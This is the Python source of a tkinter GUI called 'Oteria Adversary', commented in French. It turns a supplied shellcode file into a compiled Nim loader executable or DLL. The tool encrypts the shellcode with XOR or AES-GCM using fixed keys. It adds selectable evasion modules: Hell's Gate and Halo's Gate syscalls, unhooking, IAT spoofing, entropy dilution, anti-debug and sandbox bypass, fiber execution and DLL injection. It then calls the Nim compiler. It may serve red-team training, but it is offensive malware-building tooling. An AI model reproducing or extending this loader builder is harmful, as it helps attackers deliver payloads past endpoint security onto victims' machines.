import tkinter as tk
from tkinter import filedialog, messagebox
import modules.cypher as cypher
import modules.dll as dll
import modules.halos_gate as halos_gate
import modules.hells_gate as hells_gate
import modules.iat as iat
import modules.main as template
import modules.fiber as fiber
import modules.bypass_sandbox_and_anti_debug as bypass
import modules.unhooking as unhooking
import modules.entropy_dilution as entropy

import subprocess
import os
import traceback
from Crypto.Cipher import AES
from Crypto.Random import get_random_bytes

import re

class OteriaAdversaryApp:
    def __init__(self, root):
        self.root = root
        self.root.title("Oteria Adversary")
        self.root.geometry("800x800")  # Fenêtre plus grande
        
        # Variables pour les checkboxes - Techniques d'évasion
        self.dll_var = tk.BooleanVar()
        self.iat_var = tk.BooleanVar()
        self.halosgate_var = tk.BooleanVar()
        self.hellsgate_var = tk.BooleanVar()
        self.bypass_var = tk.BooleanVar()
        self.default_var = tk.BooleanVar()
        self.fiber_var = tk.BooleanVar()
        self.unhooking = tk.BooleanVar()
        self.hellsgate_var = tk.BooleanVar()
        self.entropy = tk.BooleanVar()

        
        # Variables pour les checkboxes - Chiffrement
        self.xor_var = tk.BooleanVar()
        self.aes_var = tk.BooleanVar()
        
        # Variables pour les chemins de fichiers
        self.input_file = ""
        self.output_folder = ""
        self.dll_name =""
        self.dll_function =""

        self.create_widgets()

     
    def generate_nim_code(self, evasion_options, encryption_options, shellcode_declaration,tag_declaration=""):
        """Génère le code Nim complet basé sur les options sélectionnées"""
        code_parts = []
        code_parts.append(template.add_import())

        
        # Ajouter le shellcode directement depuis le fichier
        code_parts.append(shellcode_declaration)
        # Ajouter les fonctions selon les options
        
        # === Techniques d'évasion ===

        if evasion_options["iat"]:
            code_parts.append(iat.apply_iat_spoofing())
        
        if evasion_options["unhooking"]:
            code_parts.append(unhooking.unhooking())

        if evasion_options["entropy"]:
            code_parts.append(entropy.entropyDilution())
        
        if evasion_options["hellsgate"]:
            code_parts.append(hells_gate.hells_gate())
        
        if evasion_options["halosgate"]:
            code_parts.append(halos_gate.halos_gate())

        if evasion_options["bypass"]:
            code_parts.append(bypass.bypass())

        if evasion_options["fiber"]:
            code_parts.append(fiber.fiber_func())
        
        # === Chiffrement ===
        if encryption_options["xor"]:
            code_parts.append(cypher.xor_cypher())
        
        if encryption_options["aes"]:
            code_parts.append(cypher.aes_cypher(tag_declaration))
        
        if evasion_options["dll"]:
            code_parts.append(dll.inject_dll( self.dll_function_entry.get(),self.iat_var.get(),self.xor_var.get(),self.aes_var.get(),self.bypass_var.get(), self.halosgate_var.get(), self.hellsgate_var.get(),self.entropy.get(),self.unhooking.get(),self.fiber_var.get()))

        # === Fonction Main ===
        main_code = template.generate_main_function(evasion_options, encryption_options)

        if not evasion_options["dll"]:
            code_parts.append(main_code)
        
        return "\n".join(code_parts)

    def update_encryption_state(self):
        """Gère l'exclusion mutuelle entre XOR et AES"""
        if self.xor_var.get():
            self.aes_checkbox.config(state="disabled")
        elif self.aes_var.get():
            self.xor_checkbox.config(state="disabled")
        else:
            self.xor_checkbox.config(state="normal")
            self.aes_checkbox.config(state="normal")

    def create_widgets(self):
        # Frame principal avec deux colonnes
        main_container = tk.Frame(self.root)
        main_container.pack(padx=20, pady=10, fill="both")
        
        # Colonne gauche
        left_column = tk.Frame(main_container)
        left_column.pack(side="left", fill="both", padx=(0, 10))
        
        # Colonne droite
        right_column = tk.Frame(main_container)
        right_column.pack(side="left", fill="both", padx=(10, 0))
        
        # === COLONNE GAUCHE: Techniques d'évasion ===
        evasion_frame = tk.LabelFrame(left_column, text="Techniques d'évasion", padx=20, pady=20)
        evasion_frame.pack(fill="both", expand=True)
        
        self.dll_checkbox = tk.Checkbutton(
            evasion_frame, 
            text="DLL Injection", 
            variable=self.dll_var,
            command=self.update_dll_state
        )
        self.dll_checkbox.pack(anchor="w", pady=5)

        dll_fields_frame = tk.Frame(evasion_frame)
        dll_fields_frame.pack(anchor="w", padx=30, pady=5, fill="x")
            
        dll_name_frame = tk.Frame(dll_fields_frame)
        dll_name_frame.pack(anchor="w", pady=2, fill="x")

        dll_name_label = tk.Label(dll_name_frame, text="Nom DLL:", width=15, anchor="w")
        dll_name_label.pack(side="left")
            
        self.dll_entry = tk.Entry(dll_name_frame, width=30)
        self.dll_entry.pack(side="left", padx=5)
        self.dll_entry.config(state="disabled", fg="gray")

        dll_func_frame = tk.Frame(dll_fields_frame)
        dll_func_frame.pack(anchor="w", pady=2, fill="x")
        
        dll_func_label = tk.Label(dll_func_frame, text="Fonction:", width=15, anchor="w")
        dll_func_label.pack(side="left")
        
        self.dll_function_entry = tk.Entry(dll_func_frame, width=30)
        self.dll_function_entry.pack(side="left", padx=5)
        self.dll_function_entry.config(state="disabled", fg="gray")

        self.unhooking_checkbox = tk.Checkbutton(
            evasion_frame,
            text="Unhooking",
            variable=self.unhooking,
            command=self.update_state
        )
        self.unhooking_checkbox.pack(anchor="w", pady=5)

        self.entropy_checkbox = tk.Checkbutton(
            evasion_frame,
            text="Entropy Dilution",
            variable=self.entropy,
            command=self.update_state
        )
        self.entropy_checkbox.pack(anchor="w", pady=5)

        self.iat_checkbox = tk.Checkbutton(
            evasion_frame,
            text="IAT Spoofing",
            variable=self.iat_var,
            command=self.update_state
        )
        self.iat_checkbox.pack(anchor="w", pady=5)
        
        self.fiber_checkbox = tk.Checkbutton(
            evasion_frame,
            text="fiber",
            variable=self.fiber_var,
            command=self.update_state
        )
        self.fiber_checkbox.pack(anchor="w", pady=5)
        
        self.default_checkbox = tk.Checkbutton(
            evasion_frame,
            text="nothing else",
            variable=self.default_var,
            command=self.update_state
        )
        self.default_checkbox.pack(anchor="w", pady=5)
        
        self.bypass_checkbox = tk.Checkbutton(
            evasion_frame,
            text="Anti debug and bypass sandbox",
            variable=self.bypass_var,
            command=self.update_state
        )
        self.bypass_checkbox.pack(anchor="w", pady=5)
        
        self.halosgate_checkbox = tk.Checkbutton(
            evasion_frame,
            text="Halo's Gate",
            variable=self.halosgate_var,
            command=self.update_state
        )
        self.halosgate_checkbox.pack(anchor="w", pady=5)
        
        self.hellsgate_checkbox = tk.Checkbutton(
            evasion_frame,
            text="Hell's Gate",
            variable=self.hellsgate_var,
            command=self.update_state
        )
        self.hellsgate_checkbox.pack(anchor="w", pady=5)
        
        # === COLONNE DROITE: Chiffrement et Fichiers ===
        
        # Frame pour le chiffrement
        encryption_frame = tk.LabelFrame(right_column, text="Chiffrement", padx=20, pady=20)
        encryption_frame.pack(fill="both", pady=(0, 10))
        
        self.xor_checkbox = tk.Checkbutton(
            encryption_frame,
            text="XOR Cipher",
            variable=self.xor_var,
            command=self.update_encryption_state
        )
        self.xor_checkbox.pack(anchor="w", pady=5)
        
        self.aes_checkbox = tk.Checkbutton(
            encryption_frame,
            text="AES-256 GCM",
            variable=self.aes_var,
            command=self.update_encryption_state
        )
        self.aes_checkbox.pack(anchor="w", pady=5)
        
        # Frame pour les fichiers
        files_frame = tk.LabelFrame(right_column, text="Fichiers", padx=20, pady=20)
        files_frame.pack(fill="both", expand=True)
        
        file_button = tk.Button(
            files_frame,
            text="Choisir fichier d'entrée (shellcode)",
            command=self.choose_file,
            width=30
        )
        file_button.pack(pady=5)
        
        self.file_label = tk.Label(
            files_frame,
            text="Aucun fichier sélectionné",
            fg="gray"
        )
        self.file_label.pack(pady=5)
        
        folder_button = tk.Button(
            files_frame,
            text="Choisir dossier de sortie",
            command=self.choose_folder,
            width=30
        )
        folder_button.pack(pady=5)
        
        self.folder_label = tk.Label(
            files_frame,
            text="Aucun dossier sélectionné",
            fg="gray"
        )
        self.folder_label.pack(pady=5)
        
        # Bouton de validation (en bas, centré)
        validate_button = tk.Button(
            self.root,
            text="Générer Loader",
            command=self.validate,
            bg="#4CAF50",
            fg="white",
            width=20,
            height=2
        )
        validate_button.pack(pady=20)
        
    def update_dll_state(self):
        """Gère l'activation/désactivation des champs DLL"""
        if self.dll_var.get():
            # Activer les champs
            self.dll_entry.config(state="normal", fg="black")
            self.dll_function_entry.config(state="normal", fg="black")
            
        else:
            # Désactiver les champs
            self.dll_entry.config(state="disabled", fg="gray")
            self.dll_function_entry.config(state="disabled", fg="gray")
            
            # Remettre les placeholders
            self.dll_entry.delete(0, tk.END)
            self.dll_function_entry.delete(0, tk.END)
        
        # Appeler update_state pour gérer les autres checkboxes
        self.update_state()

    def update_state(self):
        """Gère la logique d'activation/désactivation des checkboxes"""
        self.dll_checkbox.config(state="normal")
        self.dll_entry.config(state="disabled", fg="gray")
        self.dll_function_entry.config(state="disabled", fg="gray")
        self.iat_checkbox.config(state="normal")
        self.halosgate_checkbox.config(state="normal")
        self.hellsgate_checkbox.config(state="normal")
        self.fiber_checkbox.config(state="normal")
        self.default_checkbox.config(state="normal")


                
        if self.default_var.get():
            self.dll_checkbox.config(state="disabled")
            self.dll_entry.config(state="disabled", fg="gray")
            self.dll_function_entry.config(state="disabled", fg="gray")
            self.fiber_checkbox.config(state="disabled", fg="gray")
            self.iat_checkbox.config(state="disabled")
            self.halosgate_checkbox.config(state="disabled")
            self.hellsgate_checkbox.config(state="disabled")
            return  # Sortir de la fonction
   

        if self.fiber_var.get():
            self.iat_checkbox.config(state="disabled")
            self.halosgate_checkbox.config(state="disabled")
            self.hellsgate_checkbox.config(state="disabled")
            self.default_checkbox.config(state="disabled")
            return  
        else :
            self.iat_checkbox.config(state="normal")
            self.halosgate_checkbox.config(state="normal")
            self.hellsgate_checkbox.config(state="normal")
            self.default_checkbox.config(state="normal")
        

        if self.dll_var.get():
            self.dll_entry.config(state="normal", fg="black")
            self.dll_function_entry.config(state="normal", fg="black")
            self.default_checkbox.config(state="disabled")
            return

        if self.iat_var.get():
            self.fiber_checkbox.config(state="disabled")
            self.halosgate_checkbox.config(state="disabled")
            self.hellsgate_checkbox.config(state="disabled")
            self.default_checkbox.config(state="disabled")
            return  # Sortir de la fonction
        else :
            self.fiber_checkbox.config(state="normal")
            self.halosgate_checkbox.config(state="normal")
            self.hellsgate_checkbox.config(state="normal")
            self.default_checkbox.config(state="normal")

        # Gestion de Hell's Gate et Halo's Gate (exclusion mutuelle)
        if self.hellsgate_var.get():
            self.halosgate_checkbox.config(state="disabled")
            self.fiber_checkbox.config(state="disabled")
            self.default_checkbox.config(state="disabled")
            self.iat_checkbox.config(state="disabled")
            return

        elif self.halosgate_var.get():
            self.fiber_checkbox.config(state="disabled")
            self.default_checkbox.config(state="disabled")
            self.iat_checkbox.config(state="disabled")
            self.hellsgate_checkbox.config(state="disabled")
            return

        else:
            # Aucun des deux n'est coché, on peut réactiver les deux
            self.halosgate_checkbox.config(state="normal")
            self.hellsgate_checkbox.config(state="normal")
            self.fiber_checkbox.config(state="normal")
            self.default_checkbox.config(state="normal")
            self.iat_checkbox.config(state="normal")





    def choose_file(self):
        """Ouvre une boîte de dialogue pour sélectionner un fichier"""
        filename = filedialog.askopenfilename(
            title="Choisir un fichier d'entrée",
            filetypes=[
                ("Fichiers texte", "*.txt"),
                ("Tous les fichiers", "*.*")
            ]
        )
        if filename:
            self.input_file = filename
            # Afficher seulement le nom du fichier si le chemin est trop long
            display_name = filename.split("/")[-1] if len(filename) > 50 else filename
            self.file_label.config(text=display_name, fg="black")
            print(f"Fichier sélectionné: {filename}")
    
    def choose_folder(self):
        """Ouvre une boîte de dialogue pour sélectionner un dossier"""
        foldername = filedialog.askdirectory(initialdir=os.getcwd(),title="Choisir un dossier de sortie")
        if foldername:
            self.output_folder = foldername
            # Afficher seulement le nom du dossier si le chemin est trop long
            display_name = foldername.split("/")[-1] if len(foldername) > 50 else foldername
            self.folder_label.config(text=display_name, fg="black")
            print(f"Dossier sélectionné: {foldername}")
    
        
    def extract_shellcode_bytes(self, shellcode_declaration):
        """Extrait les bytes d'une déclaration Nim de shellcode"""
        # Chercher tous les nombres hexadécimaux (0xXX)
        hex_pattern = r'0x[0-9a-fA-F]{2}'
        matches = re.findall(hex_pattern, shellcode_declaration)
        
        # Convertir en liste de bytes
        shellcode_bytes = [int(h, 16) for h in matches]
        return shellcode_bytes

    def encrypt_xor(self, shellcode_bytes, key=0x41):
        return [b ^ key for b in shellcode_bytes]

    def encrypt_aes(self, shellcode_bytes):
        """Applique AES-GCM sur le shellcode"""
        
        # Générer clé et IV (mêmes que dans le code Nim pour cohérence)
        key = bytes([i + 10 for i in range(32)])  
        iv = bytes([i * 3 for i in range(12)])     
        
        # Convertir shellcode en bytes
        plaintext = bytes(shellcode_bytes)
        
        # Chiffrer avec AES-GCM
        cipher = AES.new(key, AES.MODE_GCM, nonce=iv)
        ciphertext, tag = cipher.encrypt_and_digest(plaintext)
        
        return list(ciphertext), list(tag)

    def bytes_to_nim_array(self, byte_list, array_name="shellcode"):
        """Convertit une liste de bytes en déclaration d'array Nim"""
        # Formater les bytes sur plusieurs lignes pour la lisibilité
        bytes_str = ""
        for i, b in enumerate(byte_list):
            if i % 12 == 0:
                bytes_str += "\n    "
            bytes_str += f"byte 0x{b:02x},"
        
        bytes_str = bytes_str.rstrip(',')  # Enlever la dernière virgule
        
        return f"var {array_name}: array[{len(byte_list)}, byte] = [{bytes_str}]"


    def validate(self):
        if not self.input_file:
            messagebox.showwarning("Attention", "Veuillez sélectionner un fichier d'entrée (shellcode)")
            return
    
        if self.dll_var.get():
            dll_name = self.dll_entry.get().strip()
            dll_function = self.dll_function_entry.get().strip()
            
            # Vérifier le nom de la DLL
            if not dll_name:
                messagebox.showwarning("Attention", "Veuillez renseigner le nom de la DLL")
                return
        
            # Vérifier le nom de la fonction
            if not dll_function:
                messagebox.showwarning("Attention", "Veuillez renseigner le nom de la fonction")
                return        
            # Stocker les valeurs
            self.dll_name = dll_name
            self.dll_function = dll_function



        # Récupérer les options d'évasion
        evasion_options = {
            "dll": self.dll_var.get(),
            "iat": self.iat_var.get(),
            "halosgate": self.halosgate_var.get(),
            "hellsgate": self.hellsgate_var.get(),
            "bypass": self.bypass_var.get(),
            "default":self.default_var.get(),
            "fiber": self.fiber_var.get(),
            "unhooking": self.unhooking.get(),
            "entropy": self.entropy.get()
        }
        
        # Récupérer les options de chiffrement
        encryption_options = {
            "xor": self.xor_var.get(),
            "aes": self.aes_var.get()
        }
        
        # Vérifier qu'au moins une option d'évasion est sélectionnée
        if not any(evasion_options.values()):
            messagebox.showwarning("Attention", "Veuillez sélectionner au moins une technique d'évasion")
            return
        
        try:
            with open(self.input_file, 'r', encoding='utf-8') as f:
                shellcode_declaration = f.read().strip()
            
            # Extraire les bytes
            shellcode_bytes = self.extract_shellcode_bytes(shellcode_declaration)
            print(f"✓ Shellcode extrait: {len(shellcode_bytes)} bytes")
            tag_declaration=""
            # Appliquer le chiffrement si nécessaire
            if self.xor_var.get():
                encrypted_bytes = self.encrypt_xor(shellcode_bytes)
                shellcode_declaration = self.bytes_to_nim_array(encrypted_bytes, "shellcode")
                print(shellcode_bytes)
                print(encrypted_bytes)
            elif self.aes_var.get():
                encrypted_bytes, tag = self.encrypt_aes(shellcode_bytes)
                shellcode_declaration = self.bytes_to_nim_array(encrypted_bytes, "shellcode")
                tag_declaration = self.bytes_to_nim_array(tag, "auth_tag")
                shellcode_declaration = shellcode_declaration + "\n\n" + tag_declaration



            # Générer le code Nim
            nim_code = self.generate_nim_code(evasion_options, encryption_options, shellcode_declaration,tag_declaration)
            
            # Sauvegarder le fichier .nim
            nim_file_path = os.path.join(self.output_folder, "loader.nim")
            with open(nim_file_path, "w", encoding="utf-8") as f:
                f.write(nim_code)
            
            print(f"✓ Fichier Nim généré: {nim_file_path}")
            
            # Compiler avec Nim
            messagebox.showinfo("Compilation", "Compilation en cours... Cela peut prendre quelques instants.")
            
            exe_path = os.path.join(self.output_folder, "loader.exe")
            
            if evasion_options["dll"]:
                print(f"dllname :{self.dll_name}")
                print(f"nim_file_path :{nim_file_path}")

                compile_result = subprocess.run(
                    ["nim", "c","-d=release","--passL:-static","--app:lib","--nomain", f"--out:{self.dll_name}.dll", nim_file_path],
                    capture_output=True,
                    text=True,
                    check=True
                )
            else:
                compile_result = subprocess.run(
                    ["nim", "c", "-d:release", f"--out:{exe_path}", nim_file_path],
                    capture_output=True,
                    text=True,
                    check=True
                )
            
            print(f"✓ Compilation réussie!")
            print(f"✓ Exécutable généré: {exe_path}")
            
            messagebox.showinfo(
                "Succès", 
                f"Loader généré avec succès!\n\n"
                f"Fichier Nim: {nim_file_path}\n"
                f"Exécutable: {exe_path}"
            )
            
        except FileNotFoundError as e:
            messagebox.showerror("Erreur", f"Fichier introuvable: {e}")
        except subprocess.CalledProcessError as e:
            messagebox.showerror(
                "Erreur de compilation", 
                f"La compilation a échoué:\n\n{e.stderr}"
            )
        except Exception as e:
            messagebox.showerror("Erreur", f"Une erreur est survenue: {str(e)}")


def main():
    root = tk.Tk()
    app = OteriaAdversaryApp(root)
    root.mainloop()


if __name__ == "__main__":
    main()
